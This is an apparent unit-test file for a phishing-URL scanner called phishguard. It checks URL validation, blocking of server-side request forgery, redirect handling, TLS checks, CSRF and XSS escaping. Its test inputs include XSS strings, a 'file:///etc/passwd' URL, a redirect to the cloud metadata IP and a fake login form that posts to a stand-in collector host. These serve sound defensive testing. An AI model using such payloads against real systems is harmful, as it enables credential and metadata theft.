import http.server
import shutil
import json
import ssl
import subprocess
import tempfile
import threading
import time
import unittest
from dataclasses import replace
from pathlib import Path

from phishguard import create_app
from phishguard.ml.predict import PhishModel
from phishguard.scanner import network
from phishguard.scanner.engine import Scanner, OfflineCollectors, StaticCollectors, NetworkCollectors
from phishguard.scanner.urltools import parse_url, URLValidationError, is_public_ip, ensure_public, BlockedTargetError
from phishguard.settings import load_settings

TMP = tempfile.mkdtemp()
S = load_settings(TMP)
MODEL = PhishModel(S.model_dir)


class TestURLs(unittest.TestCase):
    def test_validation(self):
        for bad in ["", "   ", "javascript:alert(1)", "ftp://x.com", "file:///etc/passwd", "http://a b.com", "http://localhost", "http://", "http://-bad-.com", "x" * 3000]:
            with self.assertRaises(URLValidationError, msg=bad):
                parse_url(bad)

    def test_normalisation(self):
        self.assertEqual(parse_url("example.com").url, "https://example.com/")
        self.assertTrue(parse_url("example.com").scheme_assumed)
        p = parse_url("http://2130706433/")
        self.assertEqual((p.host, p.is_ip, p.ip_obfuscated), ("127.0.0.1", True, True))
        self.assertEqual(parse_url("http://bücher.de/").host, "xn--bcher-kva.de")
        self.assertEqual(parse_url("https://a.b.co.uk/x").registered_domain, "b.co.uk")

    def test_ssrf_classification(self):
        for ip in ["127.0.0.1", "10.0.0.5", "192.168.1.1", "169.254.169.254", "::1", "100.64.0.1", "::ffff:127.0.0.1", "0.0.0.0", "fc00::1"]:
            self.assertFalse(is_public_ip(ip), ip)
        self.assertTrue(is_public_ip("8.8.8.8"))
        with self.assertRaises(BlockedTargetError):
            ensure_public(["8.8.8.8", "10.0.0.1"])


class TestEngine(unittest.TestCase):
    def setUp(self):
        self.sc = Scanner(S, MODEL, OfflineCollectors())

    def test_phishing_urls_are_danger_offline(self):
        for u in ["http://paypal-secure-login.verify-account.tk/signin?id=1", "http://185.23.4.5/bank/login.php",
                  "https://paypa1.com/login", "http://secure-update.amaz0n-support.xyz/verify/account", "http://microsoft.com@evil-host.top/login"]:
            r = self.sc.scan(u)
            self.assertEqual(r["status"], "DANGER", (u, r["risk_score"]))

    def test_failed_checks_never_safe(self):
        for u in ["https://www.google.com/", "https://example.org/", "https://github.com/"]:
            r = self.sc.scan(u)
            self.assertEqual(r["status"], "UNKNOWN", u)
            self.assertTrue(r["unavailable"])

    def test_safe_requires_evidence(self):
        net = {"dns": {"status": "ok", "addresses": ["1.2.3.4"], "blocked_addresses": []}, "ssl": {"status": "valid", "days_remaining": 50, "age_days": 20},
               "registration": {"status": "ok", "age_days": 4000, "created": "2015-01-01"}, "http": {"status": "ok", "final_url": "https://www.wikipedia.org/", "final_status": 200, "hops": [], "content": None},
               "intel": {"status": "not_configured", "providers": []}}
        self.assertEqual(self.sc.scan("https://www.wikipedia.org/", collectors=StaticCollectors(net))["status"], "SAFE")
        net2 = dict(net, registration={"status": "unavailable", "error": "x"})
        net2["ssl"] = {"status": "valid", "days_remaining": 5}
        # reputable-list match + dns + tls = 3 positives but only 1 'strong' signal -> not SAFE
        self.assertNotEqual(self.sc.scan("https://random-unlisted-site.org/", collectors=StaticCollectors(net2))["status"], "SAFE")

    def test_confirmed_intel_forces_danger(self):
        net = {"dns": {"status": "ok", "addresses": ["1.2.3.4"], "blocked_addresses": []}, "ssl": {"status": "valid", "age_days": 400}, "registration": {"status": "ok", "age_days": 4000},
               "http": {"status": "ok", "hops": [], "final_status": 200, "final_url": "https://quiet-looking.org/"},
               "intel": {"status": "ok", "providers": [{"name": "Google Safe Browsing", "status": "match", "detail": "Listed as: SOCIAL_ENGINEERING", "confirmed": True}]}}
        r = self.sc.scan("https://quiet-looking.org/", collectors=StaticCollectors(net))
        self.assertEqual(r["status"], "DANGER")
        self.assertGreaterEqual(r["confidence"], 95)

    def test_new_domain_raises_risk(self):
        net = {"dns": {"status": "ok", "addresses": ["1.2.3.4"], "blocked_addresses": []}, "ssl": {"status": "valid", "age_days": 2}, "registration": {"status": "ok", "age_days": 5, "created": "x"},
               "http": {"status": "unavailable", "error": "x"}, "intel": {"status": "not_configured", "providers": []}}
        r = self.sc.scan("https://my-new-shop.com/", collectors=StaticCollectors(net))
        self.assertIn("new_domain", [i["tag"] for i in r["indicators"]])

    def test_ugc_never_safe(self):
        net = {"dns": {"status": "ok", "addresses": ["1.2.3.4"], "blocked_addresses": []}, "ssl": {"status": "valid", "age_days": 100}, "registration": {"status": "ok", "age_days": 9000},
               "http": {"status": "ok", "hops": [], "final_status": 200, "final_url": "https://x.github.io/"}, "intel": {"status": "ok", "providers": [{"name": "A", "status": "clean", "detail": "", "confirmed": False}]}}
        self.assertNotEqual(self.sc.scan("https://x.github.io/", collectors=StaticCollectors(net))["status"], "SAFE")


class _Handler(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_GET(self):
        if self.path == "/r1":
            self.send_response(302); self.send_header("Location", "/r2"); self.end_headers()
        elif self.path == "/r2":
            self.send_response(301); self.send_header("Location", "/final"); self.end_headers()
        elif self.path == "/ssrf":
            self.send_response(302); self.send_header("Location", "http://169.254.169.254/latest/meta-data/"); self.end_headers()
        elif self.path == "/loop":
            self.send_response(302); self.send_header("Location", "/loop"); self.end_headers()
        else:
            body = b'<html><title>PayPal Login</title><form action="http://collector.evil.test/x" method=post><input type=password></form><iframe style="display:none" src=a></iframe></html>'
            self.send_response(200); self.send_header("Content-Type", "text/html"); self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)


class TestNetworkLayer(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
        cls.port = cls.srv.server_address[1]
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()
        cls.open = replace(S, allow_private_targets=True)

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()

    def test_ssrf_blocked_by_default(self):
        p = parse_url(f"http://127.0.0.1:{self.port}/final")
        dns = network.dns_lookup(p, S)
        self.assertEqual(dns["status"], "blocked")
        r = network.fetch_chain(p, dns, S)
        self.assertEqual(r["status"], "blocked")
        self.assertIsNone(r["content"])

    def test_redirect_chain_and_content(self):
        p = parse_url(f"http://127.0.0.1:{self.port}/r1")
        r = network.fetch_chain(p, network.dns_lookup(p, self.open), self.open)
        self.assertEqual([h["status_code"] for h in r["hops"]], [302, 301, 200])
        c = r["content"]
        self.assertTrue(c["has_password_field"] and c["external_form_action"] and c["hidden_iframes"] == 1)
        self.assertEqual(c["title_brands"], ["paypal"])

    def test_redirect_hop_to_metadata_ip_is_rejected(self):
        """Strict policy. Hop 0 is given a (stubbed) public address so it passes; the Location header then
        points at the cloud-metadata IP, which MUST be rejected before any request is made to it."""
        p = parse_url(f"http://127.0.0.1:{self.port}/ssrf")
        r = network.fetch_chain(p, {"addresses": ["8.8.8.8"]}, replace(S, allow_private_targets=False))
        self.assertEqual(r["status"], "blocked")
        self.assertIn("169.254.169.254", r["hops"][-1]["url"])
        self.assertIsNone(r["hops"][-1]["status_code"])   # never contacted

    def test_loop_detected(self):
        p = parse_url(f"http://127.0.0.1:{self.port}/loop")
        self.assertEqual(network.fetch_chain(p, network.dns_lookup(p, self.open), self.open)["status"], "loop")

    @unittest.skipUnless(shutil.which("openssl"), "openssl CLI not installed")
    def test_self_signed_tls_reported_invalid(self):
        d = Path(tempfile.mkdtemp())
        subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", str(d / "k.pem"), "-out", str(d / "c.pem"), "-days", "2", "-subj", "/CN=localhost"], check=True, capture_output=True)
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(d / "c.pem", d / "k.pem")
        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
        srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        try:
            p = parse_url(f"https://127.0.0.1:{srv.server_address[1]}/")
            res = network.ssl_check(p, {"addresses": ["127.0.0.1"]}, self.open)
            self.assertEqual(res["status"], "invalid")
            fetched = network.fetch_chain(p, {"addresses": ["127.0.0.1"]}, self.open)
            self.assertTrue(fetched["tls_verification_failed"])
            self.assertEqual(fetched["final_status"], 200)
        finally:
            srv.shutdown()

    def test_unreachable_is_unavailable_not_ok(self):
        p = parse_url("http://127.0.0.1:1/")
        r = network.fetch_chain(p, {"addresses": ["127.0.0.1"]}, self.open)
        self.assertEqual(r["status"], "unavailable")


class TestWebApp(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.settings = load_settings(tempfile.mkdtemp())
        cls.app = create_app(cls.settings, collectors=OfflineCollectors())
        cls.c = cls.app.test_client()
        cls.c.get("/")
        with cls.c.session_transaction() as s:
            cls.h = {"X-CSRF-Token": s["csrf"]}

    def scan(self, url):
        r = self.c.post("/api/scan", json={"url": url}, headers=self.h)
        self.assertEqual(r.status_code, 202, r.data)
        sid = r.get_json()["scan_id"]
        for _ in range(100):
            st = self.c.get(f"/api/scan/{sid}/status").get_json()
            if st["state"] in ("completed", "failed"):
                break
            time.sleep(0.1)
        self.assertEqual(st["state"], "completed", st)
        return sid

    def test_01_pages_render_empty(self):
        for path in ["/", "/scan", "/history", "/model", "/history/export.csv"]:
            self.assertEqual(self.c.get(path).status_code, 200, path)

    def test_02_security(self):
        self.assertEqual(self.c.post("/api/scan", json={"url": "http://x.com"}).status_code, 403)   # no CSRF
        for bad in ["javascript:alert(1)", "", "http://localhost/", "ftp://a.com"]:
            r = self.c.post("/api/scan", json={"url": bad}, headers=self.h)
            self.assertEqual(r.status_code, 400)
            self.assertIn("error", r.get_json())
        r = self.c.get("/")
        self.assertIn("default-src 'self'", r.headers["Content-Security-Policy"])
        self.assertEqual(self.c.get("/scan/PG-NOPE").status_code, 404)

    def test_03_full_workflow(self):
        sid = self.scan("http://paypal-secure-login.verify-account.tk/signin?id=1")
        html = self.c.get(f"/scan/{sid}").data.decode()
        self.assertIn("DANGER", html)
        self.assertIn("Brand impersonation", html)
        self.assertIn("Could not be verified", html)
        rep = self.c.get(f"/scan/{sid}/report")
        self.assertEqual(rep.status_code, 200)
        for sec in ["A. Scan information", "B. Executive summary", "D. Threat detection", "E. Security recommendations", "F. Scan timeline", "G. Final verdict"]:
            self.assertIn(sec, rep.data.decode())
        pdf = self.c.get(f"/scan/{sid}/report.pdf")
        self.assertEqual(pdf.status_code, 200)
        self.assertTrue(pdf.data.startswith(b"%PDF") and len(pdf.data) > 8000)
        Path("/tmp/sample_report.pdf").write_bytes(pdf.data)
        self.assertTrue((Path(self.settings.report_dir) / f"{sid}.pdf").exists())
        # history: search + filter
        self.assertIn(sid, self.c.get("/history?q=paypal").data.decode())
        self.assertNotIn(sid, self.c.get("/history?q=zzzz-nothing").data.decode())
        self.assertIn(sid, self.c.get("/history?status=DANGER").data.decode())
        self.assertNotIn(sid, self.c.get("/history?status=SAFE").data.decode())
        self.assertIn(sid, self.c.get("/history/export.csv").data.decode())
        # dashboard numbers come from DB
        stats = self.app.extensions["pg"]["db"].stats()
        self.assertGreaterEqual(stats["danger"], 1)
        self.assertEqual(stats["total"], stats["safe"] + stats["danger"] + stats["suspicious"] + stats["unknown"])
        # delete
        self.assertEqual(self.c.delete(f"/api/scan/{sid}").status_code, 403)
        self.assertEqual(self.c.delete(f"/api/scan/{sid}", headers=self.h).status_code, 200)
        self.assertEqual(self.c.get(f"/scan/{sid}").status_code, 404)
        self.assertFalse((Path(self.settings.report_dir) / f"{sid}.pdf").exists())
        with self.app.extensions["pg"]["db"].conn() as c:
            for t in ("scan_findings", "scan_checks", "scan_details", "reports"):
                self.assertEqual(c.execute(f"SELECT COUNT(*) n FROM {t}").fetchone()["n"], 0 if t != "x" else 0)

    def test_04_xss_in_url_is_escaped(self):
        sid = self.scan("http://evil.tk/<script>alert(1)</script>?q=\"onmouseover=x")
        html = self.c.get(f"/scan/{sid}").data.decode() + self.c.get(f"/scan/{sid}/report").data.decode()
        self.assertNotIn("<script>alert(1)</script>", html)

    def test_05_csv_export(self):
        r = self.c.get("/history/export.csv")
        self.assertEqual(r.mimetype, "text/csv")
        self.assertTrue(r.data.decode().startswith("scan_id,url,domain"))


if __name__ == "__main__":
    unittest.main(verbosity=2)
